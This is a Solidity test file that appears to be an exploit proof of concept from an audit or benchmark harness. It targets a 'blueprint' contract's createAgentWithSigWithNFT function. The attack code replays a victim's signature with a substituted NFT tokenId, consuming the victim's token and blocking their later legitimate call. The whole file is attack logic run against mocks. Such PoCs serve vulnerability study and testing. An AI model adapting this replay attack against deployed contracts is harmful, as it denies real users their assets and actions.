// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L00_r2 is ExhibitHarness {
    MockERC721 nft;
    address signer;
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER_URL = "https://app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        signer = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);

        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        // probe before: victim legitimately creates an agent with tokenId 2
        vm.prank(signer);
        bool okBefore = _probe("victimCreateAgent", address(blueprint), _sigCallData(keccak256("proj-before"), 2));
        assertTrue(okBefore, "legit create failed before attack");

        // attack: attacker replays victim's signature with substituted tokenId 1
        bytes32 pid = keccak256("proj-attack");
        (bytes memory sig,) = generateSignature(pid, PROPOSAL, SERVER_URL);
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector, pid, PROPOSAL, address(0), SERVER_URL, sig, 1
        );
        bool ok = _bypass("tokenIdSubstitution", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(uint8(blueprint.nftTokenIdMap(1)), 2, "substituted tokenId not consumed");

        // probe after: victim's fresh legitimate create with tokenId 1 now reverts
        vm.prank(signer);
        bool okAfter = _probe("victimCreateAgent", address(blueprint), _sigCallData(keccak256("proj-after"), 1));
        assertFalse(okAfter, "victim create with tokenId 1 should be blocked");
    }

    function _sigCallData(bytes32 pid, uint256 tokenId) internal view returns (bytes memory) {
        (bytes memory sig,) = generateSignature(pid, PROPOSAL, SERVER_URL);
        return abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector, pid, PROPOSAL, address(0), SERVER_URL, sig, tokenId
        );
    }
}
